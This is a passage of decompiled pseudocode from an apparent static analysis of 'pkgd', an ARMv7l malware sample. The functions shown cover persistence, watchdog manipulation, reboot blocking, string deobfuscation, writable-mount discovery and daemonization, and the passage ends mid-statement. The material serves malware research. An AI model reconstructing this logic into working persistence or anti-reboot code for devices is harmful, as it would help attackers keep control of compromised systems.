/* pkgd (STD000 v5) ARMv7l - Persistenza, watchdog, blocco del riavvio.
 * Pseudocodice da analisi statica, non compilabile. Solo funzioni del malware.
 * I nomi sono assegnati in analisi; quelli con suffisso numerico hanno funzione non confermata. */

/* ==== watchdog_and_persistence  @0x00024f58 ==== */
void watchdog_and_persistence(byte *param_1)

{
  byte bVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  undefined4 uVar7;
  undefined4 **ppuVar8;
  int *piVar9;
  int iVar10;
  uint uVar11;
  undefined4 uVar12;
  undefined4 *extraout_r2;
  char cVar13;
  char *pcVar14;
  uint uVar15;
  undefined4 uVar16;
  int extraout_r3;
  undefined4 *puVar17;
  uint uVar18;
  int iVar19;
  undefined4 **ppuVar20;
  int *piVar22;
  undefined4 *puVar23;
  int iVar24;
  uint uVar25;
  undefined1 *puVar26;
  byte *pbVar27;
  char *pcVar28;
  uint uVar29;
  bool bVar30;
  char *local_23a0;
  undefined2 *local_2398;
  uint local_2390;
  undefined4 *local_2378;
  undefined4 *local_2374;
  int local_2370;
  undefined1 local_236c;
  undefined4 *local_2368;
  undefined4 *local_2364;
  int local_2360;
  undefined2 local_235c;
  undefined1 local_235a;
  char local_2358 [32];
  char local_2338 [5];
  undefined1 local_2333;
  undefined2 local_2310;
  undefined1 local_230e;
  undefined1 local_230d [60];
  undefined1 uStack_22d1;
  undefined4 *local_22d0;
  int local_22cc;
  int local_22c8;
  int local_22c4;
  int local_22c0;
  int local_22bc;
  int local_22b8;
  int local_22b4;
  int local_22b0;
  int local_22ac;
  int local_22a8;
  int local_22a4;
  int local_22a0;
  int local_229c;
  int local_2298;
  undefined4 local_2294;
  undefined4 *local_2290;
  int local_228c;
  int local_2288;
  undefined2 local_2284;
  undefined1 local_2282;
  undefined1 local_2251;
  char local_2230 [14];
  undefined1 local_2222;
  char local_21d0 [95];
  char cStack_2171;
  undefined4 local_2170;
  undefined4 local_216c;
  undefined1 auStack_2168 [88];
  int local_2110;
  int local_210c;
  undefined1 local_20f3;
  undefined4 local_20d8;
  int local_20d4;
  int local_20d0;
  undefined2 local_20cc;
  undefined1 local_20ca;
  uint local_20c8;
  int local_2078;
  int local_2074;
  char local_2040 [4096];
  undefined4 *local_1040;
  int iStack_103c;
  undefined1 local_1037;
  uint local_1030;
  int local_1024;
  int local_1010;
  uint local_100c;
  int local_fe0;
  int local_fdc;
  undefined4 **ppuVar21;
  
  if (*(int *)(DAT_00025f4c + 0x24f68) != 0) {
    return;
  }
  piVar9 = (int *)(DAT_00025f50 + 0x24f90);
  *(int *)(DAT_00025f4c + 0x24f68) = 1;
  iVar10 = DAT_00025fc0;
  iVar2 = DAT_00025fbc;
  if (*piVar9 == 0) {
    *piVar9 = 1;
    uVar15 = DAT_00025fc8;
    iVar24 = DAT_00025f74;
    iVar3 = DAT_00025f70;
    iVar19 = DAT_00025f6c;
    pbVar27 = (byte *)(iVar2 + 0x2537f);
    pcVar28 = (char *)(iVar10 + 0x25383);
    uVar6 = DAT_00025fc4;
    do {
      uVar11 = iVar19 * (uVar6 + iVar3 + (uVar6 + iVar3 >> 0xd));
      pbVar27 = pbVar27 + 1;
      uVar25 = uVar11 + (uVar11 >> 0x11) & 7;
      uVar11 = iVar19 * (uVar6 + (uVar6 >> 0xd));
      uVar6 = uVar6 + iVar24;
      pcVar28 = pcVar28 + 1;
      *pcVar28 = (*pbVar27 << (8 - uVar25 & 0xff) | *pbVar27 >> uVar25) -
                 ((char)uVar11 + (char)(uVar11 >> 0x11));
      iVar10 = DAT_00025fd4;
      iVar2 = DAT_00025fcc;
    } while (uVar6 != uVar15);
    pcVar28 = (char *)(DAT_00025fcc + 0x253fc);
    puVar23 = (undefined4 *)(DAT_00025fd0 + 0x25400);
    *(undefined1 *)(DAT_00025fcc + 0x254a1) = 0;
    *puVar23 = pcVar28;
    iVar19 = 1;
    do {
      pcVar14 = pcVar28 + 1;
      bVar30 = iVar19 == 9;
      if (iVar19 < 10) {
        bVar30 = *pcVar28 == '\0';
      }
      if (bVar30) {
        *(char **)(iVar10 + 0x2541c + iVar19 * 4) = pcVar14;
        iVar19 = iVar19 + 1;
      }
      pcVar28 = pcVar14;
    } while ((char *)(iVar2 + 0x254a1) != pcVar14);
  }
  if (*(int *)(DAT_00025f54 + 0x24fac) == 0) {
    *(int *)(DAT_00025f54 + 0x24fac) = 1;
    iVar2 = DAT_00025f58;
    iVar10 = DAT_00025f5c + 0x24fd0;
    *(int *)(DAT_00025f58 + 0x24fcc) = iVar10;
    *(int *)(iVar2 + 0x24fd0) = iVar10;
    *(int *)(iVar2 + 0x24fd4) = iVar10;
    *(int *)(iVar2 + 0x24fd8) = iVar10;
    *(int *)(iVar2 + 0x24fdc) = iVar10;
    *(int *)(iVar2 + 0x24fe0) = iVar10;
    *(int *)(iVar2 + 0x24fe4) = iVar10;
    *(int *)(iVar2 + 0x24fe8) = iVar10;
    *(int *)(iVar2 + 0x24fec) = iVar10;
    *(int *)(iVar2 + 0x24ff0) = iVar10;
    *(int *)(iVar2 + 0x24ff4) = iVar10;
    *(int *)(iVar2 + 0x24ff8) = iVar10;
    *(int *)(iVar2 + 0x24ffc) = iVar10;
    *(int *)(iVar2 + 0x25000) = iVar10;
    *(int *)(iVar2 + 0x25004) = iVar10;
    uVar15 = DAT_00025f78;
    iVar19 = DAT_00025f74;
    iVar10 = DAT_00025f70;
    iVar2 = DAT_00025f6c;
    pcVar14 = (char *)(DAT_00025f60 + 0x25017);
    pbVar27 = (byte *)(DAT_00025f64 + 0x2501b);
    uVar6 = DAT_00025f68;
    pcVar28 = pcVar14;
    do {
      uVar11 = iVar2 * (uVar6 + iVar10 + (uVar6 + iVar10 >> 0xd));
      pbVar27 = pbVar27 + 1;
      uVar11 = uVar11 + (uVar11 >> 0x11) & 7;
      uVar25 = iVar2 * (uVar6 + (uVar6 >> 0xd));
      uVar6 = uVar6 + iVar19;
      pcVar28 = pcVar28 + 1;
      *pcVar28 = (*pbVar27 << (8 - uVar11 & 0xff) | *pbVar27 >> uVar11) -
                 ((char)uVar25 + (char)(uVar25 >> 0x11));
      iVar3 = DAT_00025f7c;
    } while (uVar6 != uVar15);
    *(undefined1 *)(DAT_00025f7c + 0x2516d) = 0;
    iVar10 = DAT_00025f84;
    iVar2 = 0;
    do {
      pcVar14 = pcVar14 + 1;
      if (*pcVar14 == '\0') {
        iVar2 = iVar2 + 1;
      }
    } while ((char *)(iVar3 + 0x2516c) != pcVar14);
    if (iVar2 == 0xf) {
      iVar19 = DAT_00025f80 + 0x250c0;
      *(int *)(DAT_00025f84 + 0x250c4) = iVar19;
      iVar2 = strlen(iVar19);
      iVar19 = iVar19 + iVar2 + 1;
      *(int *)(iVar10 + 0x250c8) = iVar19;
      iVar2 = strlen(iVar19);
      iVar19 = iVar19 + iVar2 + 1;
      *(int *)(iVar10 + 0x250cc) = iVar19;
      iVar2 = strlen(iVar19);
      iVar19 = iVar19 + iVar2 + 1;
      *(int *)(iVar10 + 0x250d0) = iVar19;
      iVar2 = strlen(iVar19);
      iVar19 = iVar19 + iVar2 + 1;
      *(int *)(iVar10 + 0x250d4) = iVar19;
      iVar2 = strlen(iVar19);
      iVar19 = iVar19 + iVar2 + 1;
      *(int *)(iVar10 + 0x250d8) = iVar19;
      iVar2 = strlen(iVar19);
      iVar19 = iVar19 + iVar2 + 1;
      *(int *)(iVar10 + 0x250dc) = iVar19;
      iVar2 = strlen(iVar19);
      iVar19 = iVar19 + iVar2 + 1;
      *(int *)(iVar10 + 0x250e0) = iVar19;
      iVar2 = strlen(iVar19);
      iVar19 = iVar19 + iVar2 + 1;
      *(int *)(iVar10 + 0x250e4) = iVar19;
      iVar2 = strlen(iVar19);
      iVar19 = iVar19 + iVar2 + 1;
      *(int *)(iVar10 + 0x250e8) = iVar19;
      iVar2 = strlen(iVar19);
      iVar19 = iVar19 + iVar2 + 1;
      *(int *)(iVar10 + 0x250ec) = iVar19;
      iVar2 = strlen(iVar19);
      iVar19 = iVar19 + iVar2 + 1;
      *(int *)(iVar10 + 0x250f0) = iVar19;
      iVar2 = strlen(iVar19);
      iVar19 = iVar19 + iVar2 + 1;
      *(int *)(iVar10 + 0x250f4) = iVar19;
      iVar2 = strlen(iVar19);
      iVar19 = iVar19 + iVar2 + 1;
      *(int *)(iVar10 + 0x250f8) = iVar19;
      iVar2 = strlen(iVar19);
      *(undefined4 *)(DAT_00025f88 + 0x251e0) = 1;
      *(int *)(iVar10 + 0x250fc) = iVar19 + iVar2 + 1;
    }
  }
  iVar2 = DAT_00025f90 + 0x25204;
  iVar10 = DAT_00025f94 + 0x25208;
  piVar9 = (int *)(DAT_00025f8c + 0x25204);
  do {
    while (iVar2 = open(iVar2,1), -1 < iVar2) {
      write(iVar2,iVar10,2);
      close(iVar2);
      iVar2 = *piVar9;
      piVar9 = piVar9 + 1;
      if (iVar2 == 0) goto LAB_00025238;
    }
    iVar2 = *piVar9;
    piVar9 = piVar9 + 1;
  } while (iVar2 != 0);
LAB_00025238:
  uVar12 = DAT_00025fa8;
  uVar7 = DAT_00025fa4;
  piVar9 = (int *)(DAT_00025f98 + 0x25258);
  iVar2 = DAT_00025f9c + 0x2525c;
  iVar10 = DAT_00025fa0 + 0x25264;
  do {
    iVar19 = FUN_0004b128(iVar2,&local_1040);
    if (((iVar19 == 0) && ((local_1030 & 0xf000) != 0x4000)) &&
       (((local_1030 & 0xf000) != 0x8000 ||
        (local_100c != (local_1010 == 0) ||
         local_100c - (local_1010 == 0) < (uint)(0x1f < local_1010 - 1U))))) {
      FUN_0004f4f0(iVar2);
      iVar19 = open(iVar2,uVar12,uVar7);
      if (-1 < iVar19) {
        write(iVar19,iVar10,0x11);
        close(iVar19);
        FUN_0004aca0(iVar2,uVar7);
      }
    }
    piVar9 = piVar9 + 1;
    iVar2 = *piVar9;
  } while (iVar2 != 0);
  piVar9 = (int *)(DAT_00025fac + 0x25300);
  if ((*piVar9 < 0) && (piVar22 = (int *)(DAT_00025fb0 + 0x25314), *piVar22 == 0)) {
    iVar2 = FUN_000213c4();
    if (iVar2 < 2) {
      iVar2 = open(*(undefined4 *)(DAT_00025fd8 + 0x2552c),DAT_00025fdc);
      *piVar9 = iVar2;
      if (-1 < iVar2) {
        local_1040 = (undefined4 *)0x1e;
        FUN_000479a4(iVar2,DAT_00025fe0,&local_1040);
        FUN_000479a4(*piVar9,DAT_00025fe4,0);
      }
    }
    else {
      *piVar22 = 1;
    }
  }
  iVar2 = pthread_create(&local_1040,0,DAT_00025fb4 + 0x2532c);
  if (iVar2 == 0) {
    FUN_0004e058(local_1040);
  }
  iVar10 = DAT_00025ff0;
  iVar2 = DAT_00025fec;
  if (*(int *)(DAT_00025fb8 + 0x25348) == 0) {
    return;
  }
  if ((param_1 == (byte *)0x0) || (uVar15 = (uint)*param_1, uVar15 == 0)) {
LAB_0002555c:
    local_2310 = (undefined2)DAT_00025fe8;
    local_230e = 0x6e;
    puVar26 = local_230d;
  }
  else {
    iVar3 = 1;
    iVar19 = 0;
    do {
      if (uVar15 < 0x5b) {
        if (((0x40 < uVar15) || (uVar15 == 0x2d)) || (uVar15 - 0x30 < 10)) {
LAB_00025484:
          *(char *)((int)&local_2310 + iVar19) = (char)uVar15;
          iVar19 = iVar3;
        }
        bVar1 = param_1[1];
      }
      else {
        if ((uVar15 == 0x5f) || (uVar15 - 0x61 < 0x1a)) goto LAB_00025484;
        bVar1 = param_1[1];
      }
      uVar15 = (uint)bVar1;
      if (uVar15 == 0) {
        if (iVar19 == 0) goto LAB_0002555c;
        puVar26 = (undefined1 *)((int)&local_2310 + iVar19);
        goto LAB_0002557c;
      }
      param_1 = param_1 + 1;
      iVar3 = iVar19 + 1;
    } while (iVar19 != 0x3f);
    puVar26 = &uStack_22d1;
  }
LAB_0002557c:
  local_2398 = &local_2310;
  *puVar26 = 0;
  snprintf(iVar2 + 0x27590,0x40,iVar10 + 0x2559c,local_2398);
  uVar15 = DAT_00025ffc;
  iVar3 = DAT_00025f74;
  iVar19 = DAT_00025f70;
  iVar10 = DAT_00025f6c;
  pcVar28 = (char *)(iVar2 + 0x29763);
  pbVar27 = (byte *)(DAT_00025ff4 + 0x255bb);
  uVar6 = DAT_00025ff8;
  do {
    uVar11 = iVar10 * (uVar6 + iVar19 + (uVar6 + iVar19 >> 0xd));
    pbVar27 = pbVar27 + 1;
    uVar25 = uVar11 + (uVar11 >> 0x11) & 7;
    uVar11 = iVar10 * (uVar6 + (uVar6 >> 0xd));
    uVar6 = uVar6 + iVar3;
    pcVar28 = pcVar28 + 1;
    *pcVar28 = (*pbVar27 << (8 - uVar25 & 0xff) | *pbVar27 >> uVar25) -
               ((char)uVar11 + (char)(uVar11 >> 0x11));
  } while (uVar6 != uVar15);
  piVar22 = (int *)(DAT_00026000 + 0x297ac);
  piVar9 = (int *)(DAT_00026000 + 0x29800);
  iVar2 = DAT_00026000 + 0x29804;
  *(undefined1 *)(DAT_00026000 + 0x29964) = 0;
  do {
    piVar22 = piVar22 + 1;
    *piVar22 = iVar2;
    iVar10 = strlen(iVar2);
    iVar2 = iVar2 + iVar10 + 1;
  } while (piVar9 != piVar22);
  local_2040[0] = '\0';
  local_235a = 0;
  local_2368 = DAT_000260b0;
  local_2364 = DAT_000260b0 + -0x27fd033;
  local_2360 = (int)DAT_000260b0 + -0xa4309c3;
  pbVar27 = (byte *)(DAT_00026004 + 0x2569f);
  pcVar28 = &cStack_2171;
  local_235c = (undefined2)DAT_00026010;
  uVar15 = DAT_00026008;
  do {
    uVar6 = DAT_00025f6c * (uVar15 + DAT_00025f70 + (uVar15 + DAT_00025f70 >> 0xd));
    pbVar27 = pbVar27 + 1;
    uVar11 = uVar6 + (uVar6 >> 0x11) & 7;
    uVar6 = DAT_00025f6c * (uVar15 + (uVar15 >> 0xd));
    uVar15 = uVar15 + DAT_00025f74;
    pcVar28 = pcVar28 + 1;
    *pcVar28 = (*pbVar27 << (8 - uVar11 & 0xff) | *pbVar27 >> uVar11) -
               ((char)uVar6 + (char)(uVar6 >> 0x11));
  } while (uVar15 != DAT_0002600c);
  local_20f3 = 0;
  local_22d0 = &local_2170;
  iVar2 = strlen(&local_2170);
  iVar10 = (int)&local_2170 + iVar2 + 1;
  local_22cc = iVar10;
  iVar2 = strlen(iVar10);
  iVar10 = iVar10 + iVar2 + 1;
  local_22c8 = iVar10;
  iVar2 = strlen(iVar10);
  iVar10 = iVar10 + iVar2 + 1;
  local_22c4 = iVar10;
  iVar2 = strlen(iVar10);
  iVar10 = iVar10 + iVar2 + 1;
  local_22c0 = iVar10;
  iVar2 = strlen(iVar10);
  iVar10 = iVar10 + iVar2 + 1;
  local_22bc = iVar10;
  iVar2 = strlen(iVar10);
  iVar10 = iVar10 + iVar2 + 1;
  local_22b8 = iVar10;
  iVar2 = strlen(iVar10);
  iVar10 = iVar10 + iVar2 + 1;
  local_22b4 = iVar10;
  iVar2 = strlen(iVar10);
  iVar10 = iVar10 + iVar2 + 1;
  local_22b0 = iVar10;
  iVar2 = strlen(iVar10);
  iVar10 = iVar10 + iVar2 + 1;
  local_22ac = iVar10;
  iVar2 = strlen(iVar10);
  iVar10 = iVar10 + iVar2 + 1;
  local_22a8 = iVar10;
  iVar2 = strlen(iVar10);
  iVar10 = iVar10 + iVar2 + 1;
  local_22a4 = iVar10;
  iVar2 = strlen(iVar10);
  iVar10 = iVar10 + iVar2 + 1;
  local_22a0 = iVar10;
  iVar2 = strlen(iVar10);
  iVar10 = iVar10 + iVar2 + 1;
  local_229c = iVar10;
  iVar2 = strlen(iVar10);
  iVar10 = iVar10 + iVar2 + 1;
  local_2298 = iVar10;
  iVar2 = strlen(iVar10);
  local_2294 = iVar10 + iVar2 + 1;
  iVar10 = FUN_0004f3bc(&local_2368,&local_1040,DAT_000260c4);
  iVar2 = DAT_00026098;
  if (0 < iVar10) {
    ppuVar8 = &local_22d0;
    iVar19 = DAT_00026014 + 0x25884;
    *(char *)((int)&local_1040 + iVar10) = '\0';
    pcVar28 = (char *)(DAT_00026018 + 0x25894);
    ppuVar20 = ppuVar8;
LAB_000258c0:
    ppuVar21 = ppuVar20 + 1;
    puVar23 = *ppuVar20;
    iVar2 = FUN_0004b150(puVar23,&local_20d8);
    if (((iVar2 == 0) && ((local_20c8 & 0xf000) == 0x4000)) &&
       (iVar2 = FUN_00021554(puVar23), iVar2 != 0)) {
      local_2378 = DAT_000260b0;
      local_2374 = DAT_000260b0 + -0x15033;
      local_2370 = (int)DAT_000260b0 + 0x401fe46;
      local_2358[0] = '\0';
      local_236c = 0;
      iVar2 = open(&local_2378,0);
      if (-1 < iVar2) {
        iVar24 = DAT_0002601c + 0x25948;
        iVar10 = 0;
        iVar3 = DAT_000260c4;
LAB_00025944:
        do {
          puVar26 = (undefined1 *)(iVar10 + iVar24);
          iVar4 = read(iVar2,puVar26,iVar3);
          if (-1 < iVar4) {
            if (iVar4 == 0) {
              close(iVar2);
              *puVar26 = 0;
              if (iVar10 < 1) goto LAB_00026230;
            }
            else {
              iVar10 = iVar10 + iVar4;
              if (iVar10 <= DAT_000260c8) {
                iVar3 = 0xfff - iVar10;
                goto LAB_00025944;
              }
              close(iVar2);
              *(undefined1 *)(iVar10 + iVar24) = 0;
            }
            if (*pcVar28 == '\0') goto LAB_00026230;
            iVar2 = DAT_00026078 + 0x25f00;
            iVar10 = DAT_0002607c + 0x25f10;
            local_2390 = 0;
            iVar3 = DAT_00026080 + 0x25f24;
            pcVar14 = pcVar28;
            goto LAB_00026178;
          }
          piVar9 = (int *)FUN_00045598();
        } while (*piVar9 == 4);
        close(iVar2);
      }
      goto LAB_00026230;
    }
    goto LAB_000258b4;
  }
joined_r0x000262e8:
  DAT_00026098 = iVar2;
  if (local_2040[0] != '\0') {
    iVar19 = DAT_0002609c + 0x26304;
    snprintf(iVar2 + 0x26300,0x1000,iVar19,local_2040);
    iVar10 = DAT_000260a0;
    snprintf(iVar2 + 0x27300,0x1000,iVar19,local_2040);
    snprintf(iVar2 + 0x28340,0x1080,*(undefined4 *)(iVar10 + 0x26350),iVar2 + 0x26300,
                 iVar2 + 0x28300);
    snprintf(iVar2 + 0x293c0,0x10c0,*(undefined4 *)(iVar10 + 0x26358),iVar2 + 0x28340);
    *(undefined4 *)(iVar2 + 0x262fc) = 1;
    if ((*(int *)(DAT_000260a4 + 0x26388) != 0) && (*(char *)(iVar2 + 0x26300) != '\0')) {
      FUN_0002352c();
    }
    iVar2 = FUN_0004b150(DAT_000260a8 + 0x263b0,&local_1040);
    if (((iVar2 != 0) || ((local_1030 & 0xf000) != 0x8000)) ||
       (((local_1030 & 0x49) == 0 || ((int)local_100c < (int)(uint)(local_1010 == 0))))) {
      puVar23 = (undefined4 *)(DAT_000260ac + 0x263d8);
      *(undefined1 *)(DAT_000260ac + 0x263dc) = 0;
      *puVar23 = 0;
    }
  }
  goto LAB_00025b5c;
LAB_00026178:
  do {
    puVar26 = (undefined1 *)strchr(pcVar14,10);
    if (puVar26 == (undefined1 *)0x0) {
      local_2290 = (undefined4 *)((uint)local_2290._1_3_ << 8);
      local_2230[0] = '\0';
      local_2338[0] = '\0';
      local_21d0[0] = '\0';
      iVar24 = FUN_0004bbdc(pcVar14,iVar2,&local_2290,local_2230,local_2338,local_21d0);
      if ((iVar24 != 4) || (local_2338[0] == '\0')) break;
      uVar15 = strlen(local_2230);
      uVar6 = strlen(puVar23);
      if (uVar6 < uVar15) break;
      iVar24 = FUN_0004ca38(puVar23,local_2230,uVar15);
      bVar30 = local_2390 == uVar15;
      if (local_2390 <= uVar15) {
        bVar30 = iVar24 == 0;
      }
      if (!bVar30) break;
LAB_00026208:
      snprintf(local_2358,0x20,iVar10,local_2338);
      local_2390 = uVar15;
      if (puVar26 == (undefined1 *)0x0) break;
    }
    else {
      *puVar26 = 0;
      local_2290 = (undefined4 *)((uint)local_2290._1_3_ << 8);
      local_2230[0] = '\0';
      local_2338[0] = '\0';
      local_21d0[0] = '\0';
      iVar24 = FUN_0004bbdc(pcVar14,iVar3,&local_2290,local_2230,local_2338,local_21d0);
      if ((iVar24 == 4) && (local_2338[0] != '\0')) {
        uVar15 = strlen(local_2230);
        uVar6 = strlen(puVar23);
        if (uVar15 <= uVar6) {
          iVar24 = FUN_0004ca38(puVar23,local_2230,uVar15);
          bVar30 = local_2390 == uVar15;
          if (local_2390 <= uVar15) {
            bVar30 = iVar24 == 0;
          }
          if (bVar30) goto LAB_00026208;
        }
      }
    }
    pcVar14 = puVar26 + 1;
  } while (puVar26[1] != '\0');
LAB_00026230:
  local_23a0 = local_2358;
  iVar2 = FUN_0004c884(local_23a0,iVar19);
  if (((((iVar2 != 0) && (iVar2 = FUN_0004c884(local_23a0,DAT_00026084 + 0x26254), iVar2 != 0)) &&
       (iVar2 = FUN_0004c884(local_23a0,DAT_00026088 + 0x26270), iVar2 != 0)) &&
      ((iVar2 = FUN_0004c884(local_23a0,DAT_0002608c + 0x26288), iVar2 != 0 &&
       (iVar2 = FUN_0004c884(local_23a0,DAT_00026090 + 0x262a0), iVar2 != 0)))) &&
     ((iVar2 = FUN_0004c884(local_23a0,DAT_00026094 + 0x262b8), iVar2 != 0 &&
      (iVar10 = FUN_00022290(puVar23,local_2398,&local_1040,local_2040), iVar2 = DAT_00026098,
      iVar10 != 0)))) goto joined_r0x000262e8;
LAB_000258b4:
  ppuVar20 = ppuVar21;
  if (&local_2290 == ppuVar21) goto LAB_0002642c;
  goto LAB_000258c0;
LAB_0002642c:
  local_2378 = DAT_000260b0;
  local_2374 = DAT_000260b0 + -0x15033;
  local_2370 = (int)DAT_000260b0 + 0x401fe46;
  pbVar27 = (byte *)(DAT_000260b4 + 0x2645b);
  pcVar28 = (char *)((int)&local_2294 + 3);
  local_236c = 0;
  uVar15 = DAT_000260b8;
  do {
    uVar6 = DAT_00026128 * (uVar15 + DAT_00026124 + (uVar15 + DAT_00026124 >> 0xd));
    pbVar27 = pbVar27 + 1;
    uVar11 = uVar6 + (uVar6 >> 0x11) & 7;
    uVar6 = DAT_00026128 * (uVar15 + (uVar15 >> 0xd));
    uVar15 = uVar15 + DAT_00026120;
    pcVar28 = pcVar28 + 1;
    *pcVar28 = (*pbVar27 << (8 - uVar11 & 0xff) | *pbVar27 >> uVar11) -
               ((char)uVar6 + (char)(uVar6 >> 0x11));
  } while (uVar15 != DAT_000260bc);
  iVar10 = 0;
  local_2251 = 0;
  iVar2 = open(&local_2378,0);
  if (-1 < iVar2) {
    iVar3 = DAT_000260c0 + 0x264fc;
    iVar19 = DAT_000260c4;
LAB_000264f8:
    do {
      puVar26 = (undefined1 *)(iVar10 + iVar3);
      iVar24 = read(iVar2,puVar26,iVar19);
      if (-1 < iVar24) {
        if (iVar24 == 0) {
          close(iVar2);
          *puVar26 = 0;
          if (iVar10 < 1) goto LAB_000265f8;
        }
        else {
          iVar10 = iVar10 + iVar24;
          if (iVar10 <= DAT_000260c8) {
            iVar19 = 0xfff - iVar10;
            goto LAB_000264f8;
          }
          close(iVar2);
          *(undefined1 *)(iVar10 + iVar3) = 0;
        }
        pcVar28 = (char *)(DAT_00026020 + 0x259c4);
        if (*pcVar28 == '\0') goto LAB_000265f8;
        iVar2 = DAT_00026024 + 0x259dc;
        iVar3 = 0;
        iVar10 = DAT_00026028 + 0x259ec;
        iVar19 = DAT_0002602c + 0x259fc;
        goto LAB_00025a64;
      }
      piVar9 = (int *)FUN_00045598();
    } while (*piVar9 == 4);
    close(iVar2);
  }
  goto LAB_000265f8;
  while( true ) {
    cVar13 = puVar26[1];
    pcVar28 = puVar26 + 1;
    if (cVar13 != '\0') {
      cVar13 = '\x01';
    }
    if (0xf < iVar3) {
      cVar13 = '\0';
    }
    if (cVar13 == '\0') break;
LAB_00025a64:
    puVar26 = (undefined1 *)strchr(pcVar28,10);
    iVar24 = DAT_00026030;
    if (puVar26 == (undefined1 *)0x0) {
      local_2230[0] = '\0';
      local_21d0[0] = '\0';
      local_2358[0] = '\0';
      local_20d8 = (undefined4 *)((uint)local_20d8._1_3_ << 8);
      iVar24 = FUN_0004bbdc(pcVar28,iVar2,local_2230,local_21d0,local_2358,&local_20d8);
      if ((((iVar24 != 4) || ((char)local_20d8 != 'r')) || (local_20d8._1_1_ != 'w')) ||
         (local_21d0[0] != '/')) break;
LAB_000265c8:
      if (local_2358[0] != '\0') {
        iVar24 = snprintf(local_2338,0x28,iVar10,local_2358);
        if ((0 < iVar24) && (iVar24 = FUN_0004cf6c(&local_2290,local_2338), iVar24 != 0)) {
          if (iVar3 < 1) {
            iVar24 = 0;
LAB_00026748:
            if (iVar24 != iVar3) goto LAB_000265d4;
          }
          else {
            iVar4 = DAT_000260cc + 0x26708;
            iVar24 = 0;
            do {
              iVar5 = FUN_0004c884(iVar4,local_21d0);
              if (iVar5 == 0) goto LAB_00026748;
              iVar24 = iVar24 + 1;
              iVar4 = iVar4 + 0x60;
            } while (iVar24 != iVar3);
          }
          iVar24 = iVar3 * 0x60;
          iVar3 = iVar3 + 1;
          snprintf(iVar24 + DAT_000260d0 + 0x26770,0x60,iVar19,local_21d0);
        }
      }
LAB_000265d4:
      if (puVar26 == (undefined1 *)0x0) break;
    }
    else {
      *puVar26 = 0;
      local_2230[0] = '\0';
      local_21d0[0] = '\0';
      local_2358[0] = '\0';
      local_20d8 = (undefined4 *)((uint)local_20d8._1_3_ << 8);
      iVar24 = FUN_0004bbdc(pcVar28,iVar24 + 0x25a20,local_2230,local_21d0,local_2358,&local_20d8);
      if (((iVar24 == 4) && ((char)local_20d8 == 'r')) &&
         ((local_20d8._1_1_ == 'w' && (local_21d0[0] == '/')))) goto LAB_000265c8;
    }
  }
  if (0 < iVar3) {
    iVar19 = DAT_00026034 + 0x25aec;
    iVar10 = 0;
    do {
      iVar2 = FUN_0004b150(iVar19,&local_20d8);
      if (((iVar2 == 0) && ((local_20c8 & 0xf000) == 0x4000)) &&
         ((iVar2 = FUN_00021554(iVar19), iVar2 != 0 &&
          (iVar24 = FUN_00022290(iVar19,local_2398,&local_1040,local_2040), iVar2 = DAT_00026098,
          iVar24 != 0)))) goto joined_r0x000262e8;
      iVar10 = iVar10 + 1;
      iVar19 = iVar19 + 0x60;
    } while (iVar10 != iVar3);
  }
LAB_000265f8:
  do {
    ppuVar20 = ppuVar8 + 1;
    puVar23 = *ppuVar8;
    iVar2 = FUN_0004b150(puVar23,&local_20d8);
    if ((((iVar2 == 0) && ((local_20c8 & 0xf000) == 0x4000)) &&
        (iVar2 = FUN_00021554(puVar23), iVar2 != 0)) &&
       (iVar10 = FUN_00022290(puVar23,local_2398,&local_1040,local_2040), iVar2 = DAT_00026098,
       iVar10 != 0)) goto joined_r0x000262e8;
    ppuVar8 = ppuVar20;
  } while (ppuVar20 != &local_2290);
  local_2040[0] = '\0';
LAB_00025b5c:
  FUN_00023ea8();
  uVar15 = DAT_00026044;
  iVar19 = DAT_00025f74;
  iVar10 = DAT_00025f70;
  iVar2 = DAT_00025f6c;
  pbVar27 = (byte *)(DAT_00026038 + 0x25b6f);
  pcVar28 = (char *)(DAT_0002603c + 0x25b73);
  uVar6 = DAT_00026040;
  do {
    uVar11 = iVar2 * (uVar6 + iVar10 + (uVar6 + iVar10 >> 0xd));
    pbVar27 = pbVar27 + 1;
    uVar25 = uVar11 + (uVar11 >> 0x11) & 7;
    uVar11 = iVar2 * (uVar6 + (uVar6 >> 0xd));
    uVar6 = uVar6 + iVar19;
    pcVar28 = pcVar28 + 1;
    *pcVar28 = (*pbVar27 << (8 - uVar25 & 0xff) | *pbVar27 >> uVar25) -
               ((char)uVar11 + (char)(uVar11 >> 0x11));
  } while (uVar6 != uVar15);
  pcVar28 = (char *)(DAT_00026048 + 0x25be4);
  *(undefined1 *)(DAT_00026048 + 0x25d22) = 0;
  cVar13 = *pcVar28;
  while (cVar13 != '\0') {
    FUN_0004f4f0(pcVar28);
    iVar2 = strlen(pcVar28);
    pcVar28 = pcVar28 + iVar2 + 1;
    cVar13 = *pcVar28;
  }
  local_216c._2_2_ = (short)((uint)local_216c >> 0x10);
  iVar2 = pthread_create(&local_1040,0,DAT_0002604c + 0x25c20);
  if (iVar2 == 0) {
    FUN_0004e058(local_1040);
  }
  local_22d0 = DAT_00026050;
  local_22cc = DAT_00026054;
  local_22c8 = CONCAT22(local_22c8._2_2_,0x6c);
  local_228c = DAT_00026058;
  local_20d4 = DAT_00026058;
  local_2288 = DAT_00026058 + -0x3830f643;
  local_2290 = DAT_0002605c;
  local_2170 = DAT_000260b0;
  local_20d8 = DAT_0002605c;
  local_20ca = 0;
  local_2284 = (undefined2)DAT_00026060;
  local_2282 = 0;
  local_216c = CONCAT22(local_216c._2_2_,99);
  local_20d0 = local_2288;
  local_20cc = local_2284;
  iVar2 = FUN_00045094(&local_2170);
  if (iVar2 == 0) {
LAB_00025d38:
    iVar2 = FUN_0004a824();
    if (iVar2 == 0) {
      FUN_0004ac50(0x11,0);
      iVar2 = open(&local_22d0,2);
      if (-1 < iVar2) {
        FUN_0004f240(iVar2,0);
        FUN_0004f240(iVar2,1);
        FUN_0004f240(iVar2,2);
        if (2 < iVar2) {
          close(iVar2);
        }
      }
      iVar2 = 3;
      do {
        iVar10 = iVar2 + 1;
        close(iVar2);
        iVar2 = iVar10;
      } while (iVar10 != 0x100);
      uVar15 = 0;
      FUN_0004592c(0xf,&local_2290,0,0,0);
      do {
        if (DAT_00026064 < uVar15) {
          if ((uVar15 * DAT_000260e0 >> 2 | uVar15 * DAT_000260e0 * 0x40000000) < DAT_000260dc) {
            persistence_check();
          }
LAB_000267dc:
          if ((((uVar15 * DAT_000260e0 >> 4 | uVar15 * DAT_000260e0 * 0x10000000) < DAT_000260e4) &&
